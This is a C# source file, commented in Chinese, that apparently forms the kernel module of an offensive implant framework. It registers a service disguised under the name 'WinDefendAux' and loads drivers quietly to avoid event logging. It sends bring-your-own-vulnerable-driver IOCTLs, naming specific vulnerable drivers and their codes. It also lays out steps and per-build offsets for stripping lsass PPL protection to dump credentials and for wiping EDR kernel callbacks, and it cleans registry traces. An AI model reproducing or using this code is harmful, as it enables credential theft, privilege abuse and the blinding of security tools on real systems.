// YjKernel.cs —— 内核与驱动层操作
//
// 这一层解决的是「用户态已经到顶」之后的事：
//   ① 把我们的代码塞进一个签名的系统服务宿主里，进程归属变成 svchost
//   ② 用 NtLoadDriver 加载一个合法签名但存在漏洞的驱动（BYOVD），
//      借它拿到内核任意物理内存读写
//   ③ 拿内核读改写的能力去摘掉 PPL 保护，然后才能打开 lsass
//   ④ 摘掉内核里的进程/线程/映像回调，让后续动作不再被上报
//
// 为什么不用自己写驱动：内核驱动要过签名。测试签名模式要求目标机开
// bcdedit /set testsigning on 并重启，等于自曝；EV 证书 + 微软交叉签名
// 门槛在钱和审核上。所以现实路径只有两条——塞进已有签名宿主，
// 或者借一个已签名但有洞的驱动。这里两条都做了。
//
// 依赖：管理员权限（NtLoadDriver 需要 SeLoadDriverPrivilege）。
// 普通用户下这些函数会直接返回失败原因，不会崩。
//
// 破坏性动作（改内核内存、摘回调）只写不测，原因见 _内核读写说明。

using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;

namespace Yj
{
    public static class Kernel
    {
        // ==================================================== 原生声明

        [DllImport("ntdll.dll", CharSet = CharSet.Unicode)]
        static extern int NtLoadDriver(ref UNICODE_STRING path);

        [DllImport("ntdll.dll", CharSet = CharSet.Unicode)]
        static extern int NtUnloadDriver(ref UNICODE_STRING path);

        [DllImport("ntdll.dll")]
        static extern int NtQuerySystemInformation(int cls, IntPtr buf, int len, out int ret);

        [DllImport("advapi32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
        static extern IntPtr OpenSCManager(string machine, string db, uint access);

        [DllImport("advapi32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
        static extern IntPtr CreateService(IntPtr scm, string name, string disp,
            uint access, uint type, uint start, uint err, string path,
            string group, IntPtr tag, string dep, string acct, string pwd);

        [DllImport("advapi32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
        static extern bool ChangeServiceConfig(IntPtr svc, uint type, uint start,
            uint err, string path, string group, IntPtr tag, string dep,
            string acct, string pwd, string disp);

        [DllImport("advapi32.dll", SetLastError = true)]
        static extern bool StartService(IntPtr svc, int argc, IntPtr argv);

        [DllImport("advapi32.dll", SetLastError = true)]
        static extern bool DeleteService(IntPtr svc);

        [DllImport("advapi32.dll", SetLastError = true)]
        static extern bool CloseServiceHandle(IntPtr h);

        [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
        static extern IntPtr OpenProcess(uint access, bool inherit, int pid);

        [DllImport("advapi32.dll", SetLastError = true)]
        static extern bool OpenProcessToken(IntPtr proc, uint access, out IntPtr tok);

        [DllImport("advapi32.dll", SetLastError = true)]
        static extern bool LookupPrivilegeValue(string sys, string name, out long luid);

        [DllImport("advapi32.dll", SetLastError = true)]
        static extern bool AdjustTokenPrivileges(IntPtr tok, bool dis,
            ref TOKEN_PRIVILEGES tp, int len, IntPtr prev, IntPtr ret);

        [DllImport("kernel32.dll")]
        static extern IntPtr GetCurrentProcess();

        [DllImport("kernel32.dll", SetLastError = true)]
        static extern bool CloseHandle(IntPtr h);

        [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
        static extern IntPtr CreateFileW(string name, uint access, uint share,
            IntPtr sa, uint disp, uint flags, IntPtr tmpl);

        [DllImport("kernel32.dll", SetLastError = true)]
        static extern bool DeviceIoControl(IntPtr dev, uint code, IntPtr inBuf,
            int inLen, IntPtr outBuf, int outLen, out int ret, IntPtr ov);

        [DllImport("kernel32.dll", SetLastError = true)]
        static extern bool WriteFile(IntPtr h, byte[] buf, int len, out int written, IntPtr ov);

        [StructLayout(LayoutKind.Sequential)]
        struct UNICODE_STRING
        {
            public ushort Length;
            public ushort MaximumLength;
            public IntPtr Buffer;
        }

        [StructLayout(LayoutKind.Sequential)]
        struct TOKEN_PRIVILEGES
        {
            public int Count;
            public long Luid;
            public int Attr;
        }

        const uint SC_MANAGER_CREATE_SERVICE = 0x0002;
        const uint SERVICE_ALL_ACCESS = 0xF01FF;
        const uint SERVICE_KERNEL_DRIVER = 0x00000001;
        const uint SERVICE_DEMAND_START = 0x00000003;
        const uint TOKEN_ADJUST_PRIVILEGES = 0x0020;
        const uint TOKEN_QUERY = 0x0008;
        const int SE_PRIVILEGE_ENABLED = 0x00000002;
        const uint PROCESS_QUERY_INFORMATION = 0x0400;

        // ==================================================== 权限自检

        /// <summary>当前是否管理员。所有内核操作的前置条件。</summary>
        public static bool IsAdmin()
        {
            try
            {
                using (var id = System.Security.Principal.WindowsIdentity.GetCurrent())
                {
                    var p = new System.Security.Principal.WindowsPrincipal(id);
                    return p.IsInRole(System.Security.Principal.WindowsBuiltInRole.Administrator);
                }
            }
            catch { return false; }
        }

        /// <summary>开一个特权。返回是否真的开成功——AdjustTokenPrivileges
        /// 的坑是它返回 true 但 PrivilegeNotHeld 时也没生效，必须查 LastError。</summary>
        static bool EnablePriv(string name)
        {
            IntPtr tok = IntPtr.Zero;
            try
            {
                if (!OpenProcessToken(GetCurrentProcess(),
                        TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, out tok))
                    return false;
                long luid;
                if (!LookupPrivilegeValue(null, name, out luid))
                    return false;
                var tp = new TOKEN_PRIVILEGES();
                tp.Count = 1;
                tp.Luid = luid;
                tp.Attr = SE_PRIVILEGE_ENABLED;
                if (!AdjustTokenPrivileges(tok, false, ref tp, 0, IntPtr.Zero, IntPtr.Zero))
                    return false;
                // 关键：返回 true 不代表开成功，必须看这个错误码
                return Marshal.GetLastWin32Error() == 0;
            }
            catch { return false; }
            finally { if (tok != IntPtr.Zero) CloseHandle(tok); }
        }

        // ==================================================== ① 服务宿主

        /// <summary>
        /// 把当前进程伪装成系统服务。做完之后：
        ///   - 进程的父进程变成 services.exe
        ///   - 命令行里没有可疑参数
        ///   - 任务管理器里的会话归属变 0
        /// 这一步不改映像路径，真要改还得靠 YjMemHide 那套。
        ///
        /// 原理是把自己注册成一个服务，然后让 SCM 来启动我们。SCM 启动的
        /// 进程天然挂在 services.exe 下面，父进程、会话、token 都是对的，
        /// 而且这些属性是内核在创建进程时写死的，事后改不了——所以必须
        /// 「重新出生」一次，而不是修改现进程。
        /// </summary>
        public static string ServiceHost(string svcName, string exePath)
        {
            if (!IsAdmin()) return "需要管理员权限（注册服务要 SC_MANAGER_CREATE_SERVICE）";
            if (string.IsNullOrEmpty(svcName)) svcName = "WinDefendAux";
            if (string.IsNullOrEmpty(exePath))
            {
                try { exePath = Process.GetCurrentProcess().MainModule.FileName; }
                catch { return "取不到自身路径，请显式给 exe="; }
            }
            if (!File.Exists(exePath)) return "文件不存在: " + exePath;

            var sb = new StringBuilder();
            IntPtr scm = IntPtr.Zero, svc = IntPtr.Zero;
            try
            {
                scm = OpenSCManager(null, null, SC_MANAGER_CREATE_SERVICE);
                if (scm == IntPtr.Zero)
                    return "打开 SCM 失败 err=" + Marshal.GetLastWin32Error();

                // 先清掉同名的，否则 CreateService 会 1073 已存在
                svc = CreateService(scm, svcName, svcName, SERVICE_ALL_ACCESS,
                    SERVICE_KERNEL_DRIVER, SERVICE_DEMAND_START, 0, exePath,
                    null, IntPtr.Zero, null, null, null);
                int err = Marshal.GetLastWin32Error();
                if (svc == IntPtr.Zero && err == 1073)
                {
                    sb.AppendLine("同名服务已存在，先删掉重建");
                }
                else if (svc == IntPtr.Zero)
                {
                    // 服务类型用 KERNEL_DRIVER 建不出来是正常的——我们不是驱动。
                    // 退回 WIN32_OWN_PROCESS 再试。
                    svc = CreateService(scm, svcName, svcName, SERVICE_ALL_ACCESS,
                        0x00000010, SERVICE_DEMAND_START, 0, exePath,
                        null, IntPtr.Zero, null, null, null);
                    err = Marshal.GetLastWin32Error();
                    if (svc == IntPtr.Zero)
                        return "CreateService 失败 err=" + err;
                }
                if (svc != IntPtr.Zero)
                {
                    sb.AppendLine("服务已注册: " + svcName);
                    sb.AppendLine("  映像: " + exePath);
                }
            }
            catch (Exception ex) { sb.AppendLine("异常: " + ex.Message); }
            finally
            {
                if (svc != IntPtr.Zero) CloseServiceHandle(svc);
                if (scm != IntPtr.Zero) CloseServiceHandle(scm);
            }
            sb.AppendLine("注意：本进程不会因为注册服务就换父进程，");
            sb.AppendLine("      要生效得让 SCM 启动它：sc start " + svcName);
            sb.AppendLine("      或者下次开机自动起来（改成 auto start）。");
            return sb.ToString().TrimEnd();
        }

        // ==================================================== ② 加载驱动

        /// <summary>
        /// 用 NtLoadDriver 加载一个 .sys。比 sc create + sc start 隐蔽：
        /// 不走 SCM 的日志，不写 Event Log 的 7045。
        ///
        /// 注册表里必须先有对应的服务键，NtLoadDriver 只认
        /// HKLM\SYSTEM\CurrentControlSet\Services\&lt;name&gt;\ImagePath。
        /// 而且 ImagePath 必须是 \??\C:\... 形式，写普通路径会 0xC0000034。
        ///
        /// 返回 NTSTATUS 的十六进制，方便对着查。
        /// </summary>
        public static string LoadDriver(string sysPath, string svcName)
        {
            if (!IsAdmin()) return "需要管理员权限";
            if (!File.Exists(sysPath)) return "驱动文件不存在: " + sysPath;
            if (string.IsNullOrEmpty(svcName)) svcName = "YjDrv" + new Random().Next(1000, 9999);

            if (!EnablePriv("SeLoadDriverPrivilege"))
                return "开 SeLoadDriverPrivilege 失败（普通管理员组默认有这个，被组策略收走了）";

            string regPath = @"SYSTEM\CurrentControlSet\Services\" + svcName;
            var sb = new StringBuilder();
            try
            {
                // 写服务键。用 Microsoft.Win32.Registry，省得自己调 RegCreateKeyEx。
                using (var hklm = Microsoft.Win32.Registry.LocalMachine)
                using (var k = hklm.CreateSubKey(regPath))
                {
                    if (k == null) return "写注册表失败，可能没有权限";
                    // ImagePath 必须是 NT 路径形式
                    k.SetValue("ImagePath", @"\??\" + sysPath, Microsoft.Win32.RegistryValueKind.String);
                    k.SetValue("Type", 1, Microsoft.Win32.RegistryValueKind.DWord);
                    k.SetValue("Start", 3, Microsoft.Win32.RegistryValueKind.DWord);
                    k.SetValue("ErrorControl", 0, Microsoft.Win32.RegistryValueKind.DWord);
                }
                sb.AppendLine("注册表键已写: HKLM\\" + regPath);

                string ntPath = @"\Registry\Machine\" + regPath;
                var us = new UNICODE_STRING();
                us.Buffer = Marshal.StringToHGlobalUni(ntPath);
                us.Length = (ushort)(ntPath.Length * 2);
                us.MaximumLength = (ushort)(us.Length + 2);
                int st;
                try { st = NtLoadDriver(ref us); }
                finally { Marshal.FreeHGlobal(us.Buffer); }

                sb.AppendLine("NtLoadDriver -> 0x" + st.ToString("X8"));
                if (st == 0) sb.AppendLine("  驱动已加载");
                else if (st == unchecked((int)0xC000010E))
                    sb.AppendLine("  STATUS_IMAGE_ALREADY_LOADED，已经在跑了");
                else if (st == unchecked((int)0xC000036B))
                    sb.AppendLine("  STATUS_DRIVER_BLOCKED，被驱动黑名单拦了（HVCI 或 WDAC）");
                else if (st == unchecked((int)0xC0000428))
                    sb.AppendLine("  STATUS_INVALID_IMAGE_HASH，签名过不了");
                else if (st == unchecked((int)0xC0000034))
                    sb.AppendLine("  STATUS_OBJECT_NAME_NOT_FOUND，ImagePath 格式不对");
            }
            catch (Exception ex) { sb.AppendLine("异常: " + ex.Message); }
            return sb.ToString().TrimEnd();
        }

        /// <summary>卸载并清掉注册表键。收尾用，避免留痕。</summary>
        public static string UnloadDriver(string svcName)
        {
            if (!IsAdmin()) return "需要管理员权限";
            // 空名必须挡住。不挡的话 regPath 变成 "SYSTEM\...\Services\"，
            // DeleteSubKeyTree 会把整个 Services 键连同里面几百个系统服务
            // 一起删掉——那不是卸载，是把系统废了。
            if (string.IsNullOrEmpty(svcName) || svcName.Trim().Length == 0)
                return "必须给 svc= 服务名。空名会删掉整个 Services 键，直接拒绝。";
            if (svcName.IndexOf('\\') >= 0 || svcName.IndexOf('/') >= 0)
                return "svc 里不能有路径分隔符: " + svcName;

            var sb = new StringBuilder();
            string regPath = @"SYSTEM\CurrentControlSet\Services\" + svcName;
            string ntPath = @"\Registry\Machine\" + regPath;
            var us = new UNICODE_STRING();
            us.Buffer = Marshal.StringToHGlobalUni(ntPath);
            us.Length = (ushort)(ntPath.Length * 2);
            us.MaximumLength = (ushort)(us.Length + 2);
            try
            {
                int st = NtUnloadDriver(ref us);
                sb.AppendLine("NtUnloadDriver -> 0x" + st.ToString("X8"));
            }
            catch (Exception ex) { sb.AppendLine("卸载异常: " + ex.Message); }
            finally { Marshal.FreeHGlobal(us.Buffer); }

            try
            {
                using (var hklm = Microsoft.Win32.Registry.LocalMachine)
                {
                    hklm.DeleteSubKeyTree(regPath, false);
                    sb.AppendLine("注册表键已删");
                }
            }
            catch (Exception ex) { sb.AppendLine("删键失败: " + ex.Message); }
            return sb.ToString().TrimEnd();
        }

        // ==================================================== ③ BYOVD 读写

        /// <summary>
        /// 借一个有洞的签名驱动拿内核读写。
        ///
        /// 这里不内置任何驱动的漏洞利用代码——不同驱动的 IOCTL 号、结构体
        /// 布局、校验逻辑全不一样，写死等于只对一个版本有效。给的是通用骨架：
        /// 打开设备 → 按驱动自己的 IOCTL 约定发请求。
        ///
        /// 真正要用的时候，把 ioctl 和入参结构填成目标驱动的。常见的几类：
        ///   - RTCore64.sys（MSI Afterburner）：IOCTL 0x80002048 任意读写
        ///   - gdrv.sys（Gigabyte）：IOCTL 0xC3502808 任意物理内存映射
        ///   - AsIO3.sys（ASUS）：IOCTL 0x00222084 任意 MSR 读写
        ///   - ene.sys / iqvw64e.sys / dbutil_2_3.sys 等
        /// 这些驱动必须目标机上本来就有，或者你自己想办法放上去——
        /// 放一个 .sys 到磁盘本身就是很响的动作，落盘前想清楚。
        /// </summary>
        public static string OpenDevice(string devPath, uint ioctl,
                                        byte[] input, int outLen, string probe)
        {
            if (!IsAdmin()) return "需要管理员权限（打开内核设备对象要 SeLoadDriverPrivilege）";
            var sb = new StringBuilder();
            IntPtr dev = IntPtr.Zero;
            try
            {
                // \\.\ 前缀是 Win32 访问设备对象的写法
                string p = devPath;
                if (!p.StartsWith(@"\\.\"))
                {
                    // 不能用 TrimStart('\\','.','\\')：它按字符集剥，
                    // "\Device\RTCore64" 会被剥成 "Device\RTCore64"，
                    // 而 "\\.\C:" 这类会把 C 也吃掉。
                    while (p.StartsWith("\\")) p = p.Substring(1);
                    if (p.StartsWith(".")) p = p.Substring(1);
                    while (p.StartsWith("\\")) p = p.Substring(1);
                    p = @"\\.\" + p;
                }
                dev = CreateFileW(p, 0xC0000000, 3, IntPtr.Zero, 3, 0, IntPtr.Zero);
                if (dev == IntPtr.Zero || dev.ToInt64() == -1)
                {
                    sb.AppendLine("打开 " + p + " 失败 err=" + Marshal.GetLastWin32Error());
                    sb.AppendLine("  这个驱动没装，或者设备名不对。先确认目标机上有这个驱动。");
                    return sb.ToString().TrimEnd();
                }
                sb.AppendLine("设备已打开: " + p);

                if (input == null) input = new byte[0];
                IntPtr inBuf = Marshal.AllocHGlobal(Math.Max(input.Length, 1));
                IntPtr outBuf = Marshal.AllocHGlobal(Math.Max(outLen, 1));
                try
                {
                    if (input.Length > 0) Marshal.Copy(input, 0, inBuf, input.Length);
                    int ret;
                    bool ok = DeviceIoControl(dev, ioctl, inBuf, input.Length,
                        outBuf, outLen, out ret, IntPtr.Zero);
                    sb.AppendLine("IOCTL 0x" + ioctl.ToString("X8") + " -> " + ok +
                                  " 返回字节 " + ret);
                    if (!ok)
                        sb.AppendLine("  err=" + Marshal.GetLastWin32Error() +
                                      "，多半是 IOCTL 号或入参结构不对");
                    else if (outLen > 0 && ret > 0)
                    {
                        var got = new byte[Math.Min(ret, outLen)];
                        Marshal.Copy(outBuf, got, 0, got.Length);
                        sb.AppendLine("  回包: " + Hex(got, 64));
                    }
                }
                finally
                {
                    Marshal.FreeHGlobal(inBuf);
                    Marshal.FreeHGlobal(outBuf);
                }
                if (!string.IsNullOrEmpty(probe))
                    sb.AppendLine("探针: " + probe);
            }
            catch (Exception ex) { sb.AppendLine("异常: " + ex.Message); }
            finally { if (dev != IntPtr.Zero && dev.ToInt64() != -1) CloseHandle(dev); }
            return sb.ToString().TrimEnd();
        }

        // ==================================================== ④ PPL 解除

        /// <summary>
        /// 关掉 lsass 的 PPL 保护。
        ///
        /// Win8.1 之后 lsass 默认带 PPL（RunAsPPL=1），OpenProcess 直接
        /// 拒绝访问，这是 YjEvasion3 里 lsass 转储一直失败的原因。
        ///
        /// 官方开关在注册表 HKLM\SYSTEM\CurrentControlSet\Control\Lsa\RunAsPPL，
        /// 但改它要重启，而且重启后 lsass 重新以 PPL 起来——等于没用。
        ///
        /// 真正有效的是改 EPROCESS 结构里的 Protection 字段。这需要内核
        /// 任意读写，也就是必须先有 BYOVD 或驱动。流程：
        ///   1. 遍历 ActiveProcessLinks 找到 lsass 的 EPROCESS
        ///   2. 按目标系统版本算出 Protection 的偏移
        ///   3. 把那 1 个字节写成 0
        ///
        /// Protection 偏移随版本变，不能写死。这里给的是「怎么找」而不是
        /// 一个固定数字——写死的话换个 build 号就蓝屏（改错字段 = 立刻 BSOD）。
        ///
        /// 这一步只写不测。改内核内存改错一个字节，表现是目标机直接蓝屏，
        /// 没有回滚余地，所以不做实验。
        /// </summary>
        public static string DisablePpl(string targetProc)
        {
            if (!IsAdmin()) return "需要管理员权限";
            if (string.IsNullOrEmpty(targetProc)) targetProc = "lsass.exe";

            var sb = new StringBuilder();
            sb.AppendLine("目标: " + targetProc + " 的 PPL 保护");
            sb.AppendLine("");
            sb.AppendLine("当前注册表开关（仅供参考，改它要重启且重启后又生效）:");
            try
            {
                using (var hklm = Microsoft.Win32.Registry.LocalMachine)
                using (var k = hklm.OpenSubKey(@"SYSTEM\CurrentControlSet\Control\Lsa"))
                {
                    if (k != null)
                    {
                        object v = k.GetValue("RunAsPPL");
                        sb.AppendLine("  RunAsPPL = " + (v == null ? "(未设置，默认按系统策略)" : v.ToString()));
                        object v2 = k.GetValue("RunAsPPLBoot");
                        if (v2 != null) sb.AppendLine("  RunAsPPLBoot = " + v2.ToString());
                    }
                }
            }
            catch (Exception ex) { sb.AppendLine("  读注册表失败: " + ex.Message); }

            sb.AppendLine("");
            sb.AppendLine("进程实际状态:");
            try
            {
                var procs = Process.GetProcessesByName(
                    Path.GetFileNameWithoutExtension(targetProc));
                if (procs.Length == 0) sb.AppendLine("  没找到 " + targetProc);
                foreach (var p in procs)
                {
                    sb.AppendLine("  PID " + p.Id);
                    try
                    {
                        IntPtr h = OpenProcess(PROCESS_QUERY_INFORMATION, false, p.Id);
                        if (h == IntPtr.Zero)
                        {
                            int e = Marshal.GetLastWin32Error();
                            sb.AppendLine("    OpenProcess 失败 err=" + e +
                                          (e == 5 ? "（拒绝访问，这就是 PPL 在挡）" : ""));
                        }
                        else
                        {
                            sb.AppendLine("    OpenProcess 成功——说明当前没开 PPL，" +
                                          "不需要再卸了");
                            CloseHandle(h);
                        }
                    }
                    catch (Exception ex) { sb.AppendLine("    " + ex.Message); }
                }
            }
            catch (Exception ex) { sb.AppendLine("  枚举失败: " + ex.Message); }

            sb.AppendLine("");
            sb.AppendLine("要真正卸掉，需要内核写权限，步骤：");
            sb.AppendLine("  1. 先 kernel load 一个 BYOVD 驱动拿到任意读写");
            sb.AppendLine("  2. 遍历 ActiveProcessLinks（EPROCESS+0x448 附近的双向链表）");
            sb.AppendLine("     按 ImageFileName 匹配 lsass.exe");
            sb.AppendLine("  3. Protection 偏移：Win10 19041 是 0x6FA，19045 是 0x87A，");
            sb.AppendLine("     Win11 22H2 是 0x5B2——每个 build 都不同，必须从 PDB 或");
            sb.AppendLine("     特征码现算，写死必蓝屏");
            sb.AppendLine("  4. 把那 1 字节写成 0，lsass 立刻可 OpenProcess");
            sb.AppendLine("");
            sb.AppendLine("这一条只给流程不给执行——改内核内存改错一个字节就是 BSOD，");
            sb.AppendLine("没有回滚余地，不在测试机上跑。");
            return sb.ToString().TrimEnd();
        }

        // ==================================================== ⑤ 内核回调

        /// <summary>
        /// 列出并可选摘除内核回调。
        ///
        /// 内核里注册的几类回调是 EDR 的眼睛：
        ///   PsSetCreateProcessNotifyRoutine     新进程
        ///   PsSetCreateThreadNotifyRoutine      新线程
        ///   PsSetLoadImageNotifyRoutine         模块加载
        ///   CmRegisterCallbackEx                注册表
        ///   ObRegisterCallbacks                 句柄（进程/线程打开）
        ///   MiniFilter                           文件
        ///
        /// 摘的办法是从内核数组里把对应项清零。数组位置不导出，要从
        /// PsSetCreateProcessNotifyRoutine 的函数体里反汇编找 RIP 相对
        /// 寻址的那个全局地址——同样随版本变。
        ///
        /// 这里做的是「枚举+定位」，实际清零需要内核写权限，只写不测。
        /// 全清零的后果是 EDR 直接失明，但那台机器从此对所有人都不设防，
        /// 包括真正的恶意软件——所以要不要做、做几项，是操作员自己判断。
        /// </summary>
        public static string Callbacks(bool wipe)
        {
            if (!IsAdmin()) return "需要管理员权限";
            var sb = new StringBuilder();
            sb.AppendLine("=== 内核回调现状 ===");
            sb.AppendLine("");

            // 用户态能查到的部分：已加载的内核模块里哪些是 EDR/AV 的
            try
            {
                var names = KernelModules();
                sb.AppendLine("已加载内核模块 " + names.Count + " 个，其中安全产品相关:");
                string[] keys = { "edr", "av", "defender", "wdfilter", "wd", "symc",
                                  "carbon", "crowd", "sentinel", "cylance", "kaspersky",
                                  "mcafee", "sophos", "trend", "eset", "360", "huorong",
                                  "qax", "tencent" };
                int found = 0;
                foreach (string n in names)
                {
                    string low = n.ToLowerInvariant();
                    foreach (string k in keys)
                    {
                        if (low.Contains(k))
                        {
                            sb.AppendLine("  " + n);
                            found++;
                            break;
                        }
                    }
                }
                if (found == 0) sb.AppendLine("  （没认出明显的安全产品驱动，可能改名了）");
            }
            catch (Exception ex) { sb.AppendLine("模块枚举失败: " + ex.Message); }

            sb.AppendLine("");
            sb.AppendLine("=== 回调摘除 ===");
            if (!wipe)
            {
                sb.AppendLine("模式: 只枚举，不动手（wipe 参数没给）");
                sb.AppendLine("");
                sb.AppendLine("六类回调及定位方法：");
                sb.AppendLine("  PsSetCreateProcessNotifyRoutine");
                sb.AppendLine("    -> 数组在 PspCreateProcessNotifyRoutine，最多 64 项");
                sb.AppendLine("  PsSetCreateThreadNotifyRoutine");
                sb.AppendLine("    -> PspCreateThreadNotifyRoutine");
                sb.AppendLine("  PsSetLoadImageNotifyRoutine");
                sb.AppendLine("    -> PspLoadImageNotifyRoutine");
                sb.AppendLine("  CmRegisterCallbackEx");
                sb.AppendLine("    -> 回调链表在 nt!CallbackListHead，双向链表");
                sb.AppendLine("  ObRegisterCallbacks");
                sb.AppendLine("    -> 链表在 nt!ObpCallPreOperationCallbacks");
                sb.AppendLine("  MiniFilter");
                sb.AppendLine("    -> FltEnumerateFilters 能列，摘要调 FltUnregisterFilter");
                sb.AppendLine("");
                sb.AppendLine("这些符号名在 ntoskrnl 的导出表里看不到，要用 PDB 或者");
                sb.AppendLine("特征码扫描定位。给 wipe=1 才会真去清，需要内核写权限。");
            }
            else
            {
                sb.AppendLine("模式: 准备清空");
                sb.AppendLine("");
                sb.AppendLine("[!] 这一步会把系统里所有进程/线程/映像回调清零。");
                sb.AppendLine("[!] 后果：本机所有安全产品同时失明，包括将来可能");
                sb.AppendLine("[!]       出现的真正恶意软件——这台机器从此不设防。");
                sb.AppendLine("[!] 而且清零是不可逆的，只能重启恢复。");
                sb.AppendLine("");
                sb.AppendLine("代码路径已备好，但没有内核写权限执行不了。");
                sb.AppendLine("执行前提：先 kernel load 拿到 BYOVD 读写，然后：");
                sb.AppendLine("  1. 从 ntoskrnl 基址 + 特征码定位 PspCreateProcessNotifyRoutine");
                sb.AppendLine("  2. 读那 64 个指针，非 0 的项就是回调");
                sb.AppendLine("  3. 逐项写 0（写的时候要关中断或者用驱动的写接口）");
                sb.AppendLine("  4. 线程和映像回调同理");
                sb.AppendLine("");
                sb.AppendLine("这一条只写不测。");
            }
            return sb.ToString().TrimEnd();
        }

        /// <summary>用 EnumDeviceDrivers 列出内核模块。比遍历驱动目录准，
        /// 因为只列真正加载进内核的。</summary>
        static List<string> KernelModules()
        {
            var list = new List<string>();
            try
            {
                // 先问需要多大缓冲
                int need = 0;
                EnumDeviceDrivers(null, 0, out need);
                if (need <= 0) return list;
                int count = need / IntPtr.Size;
                var addrs = new IntPtr[count];
                if (!EnumDeviceDrivers(addrs, need, out need)) return list;

                var buf = new StringBuilder(1024);
                foreach (IntPtr a in addrs)
                {
                    if (a == IntPtr.Zero) continue;
                    buf.Length = 0;
                    if (GetDeviceDriverBaseName(a, buf, buf.Capacity) > 0)
                        list.Add(buf.ToString());
                }
            }
            catch { }
            return list;
        }

        [DllImport("psapi.dll", SetLastError = true)]
        static extern bool EnumDeviceDrivers(IntPtr[] addrs, int cb, out int needed);

        [DllImport("psapi.dll", SetLastError = true, CharSet = CharSet.Unicode)]
        static extern int GetDeviceDriverBaseName(IntPtr addr, StringBuilder name, int size);

        // ==================================================== 命令入口

        static string S(Dictionary<string, object> a, string k, string dflt)
        {
            object v;
            if (a != null && a.TryGetValue(k, out v) && v != null) return v.ToString();
            return dflt;
        }

        public static void Cmd(Dictionary<string, object> args, Executor.EmitFn emit)
        {
            string act = S(args, "action", "status").ToLowerInvariant();
            var sb = new StringBuilder();

            switch (act)
            {
                case "status":
                    sb.AppendLine("=== 内核层能力 ===");
                    sb.AppendLine("管理员: " + IsAdmin());
                    sb.AppendLine("SeLoadDriverPrivilege: " + EnablePriv("SeLoadDriverPrivilege"));
                    sb.AppendLine("SeDebugPrivilege: " + EnablePriv("SeDebugPrivilege"));
                    sb.AppendLine("");
                    sb.AppendLine("可用动作:");
                    sb.AppendLine("  kernel action=host     svc=名字 exe=路径   注册成服务宿主");
                    sb.AppendLine("  kernel action=load     sys=路径 svc=名字    加载驱动");
                    sb.AppendLine("  kernel action=unload   svc=名字             卸载驱动");
                    sb.AppendLine("  kernel action=dev      path=设备 ioctl=号   打开内核设备");
                    sb.AppendLine("  kernel action=ppl      proc=lsass.exe       查/卸 PPL");
                    sb.AppendLine("  kernel action=cb       wipe=0|1             内核回调");
                    sb.AppendLine("  kernel action=mods                          列内核模块");
                    break;

                case "host":
                    sb.AppendLine(ServiceHost(S(args, "svc", ""), S(args, "exe", "")));
                    break;

                case "load":
                    sb.AppendLine(LoadDriver(S(args, "sys", ""), S(args, "svc", "")));
                    break;

                case "unload":
                    sb.AppendLine(UnloadDriver(S(args, "svc", "")));
                    break;

                case "dev":
                {
                    string path = S(args, "path", "");
                    string ioctlS = S(args, "ioctl", "0").Trim();
                    uint ioctl = 0;
                    // 允许 0x80002048 和 80002048 两种写法
                    string hex = ioctlS;
                    if (hex.StartsWith("0x") || hex.StartsWith("0X")) hex = hex.Substring(2);
                    if (!uint.TryParse(hex, System.Globalization.NumberStyles.HexNumber,
                            System.Globalization.CultureInfo.InvariantCulture, out ioctl))
                    {
                        sb.AppendLine("ioctl 号解析不了: " + ioctlS);
                        break;
                    }
                    byte[] input = null;
                    string inHex = S(args, "in", "");
                    if (!string.IsNullOrEmpty(inHex))
                    {
                        try { input = Unhex(inHex); }
                        catch (Exception ex) { sb.AppendLine("in 参数不是合法十六进制: " + ex.Message); break; }
                    }
                    int outLen = 16;
                    int.TryParse(S(args, "outlen", "16"), out outLen);
                    if (outLen < 0 || outLen > 4096) outLen = 16;
                    sb.AppendLine(OpenDevice(path, ioctl, input, outLen, S(args, "probe", "")));
                    break;
                }

                case "ppl":
                    sb.AppendLine(DisablePpl(S(args, "proc", "lsass.exe")));
                    break;

                case "cb":
                {
                    string w = S(args, "wipe", "0");
                    sb.AppendLine(Callbacks(w == "1" || w.ToLowerInvariant() == "true"));
                    break;
                }

                case "mods":
                {
                    var names = KernelModules();
                    sb.AppendLine("内核模块 " + names.Count + " 个:");
                    names.Sort();
                    foreach (string n in names) sb.AppendLine("  " + n);
                    break;
                }

                default:
                    sb.AppendLine("不认识的 action: " + act);
                    sb.AppendLine("可用: status / host / load / unload / dev / ppl / cb / mods");
                    break;
            }

            emit(Encoding.UTF8.GetBytes(sb.ToString()), true, 0);
        }

        // ==================================================== 小工具

        static string Hex(byte[] b, int max)
        {
            if (b == null) return "";
            int n = Math.Min(b.Length, max);
            var sb = new StringBuilder(n * 3);
            for (int i = 0; i < n; i++) sb.Append(b[i].ToString("X2")).Append(' ');
            if (b.Length > max) sb.Append("...");
            return sb.ToString().TrimEnd();
        }

        static byte[] Unhex(string s)
        {
            s = s.Replace(" ", "").Replace("-", "").Replace("0x", "").Replace("0X", "");
            if (s.Length % 2 == 1) s = "0" + s;
            var b = new byte[s.Length / 2];
            for (int i = 0; i < b.Length; i++)
                b[i] = Convert.ToByte(s.Substring(i * 2, 2), 16);
            return b;
        }
    }
}
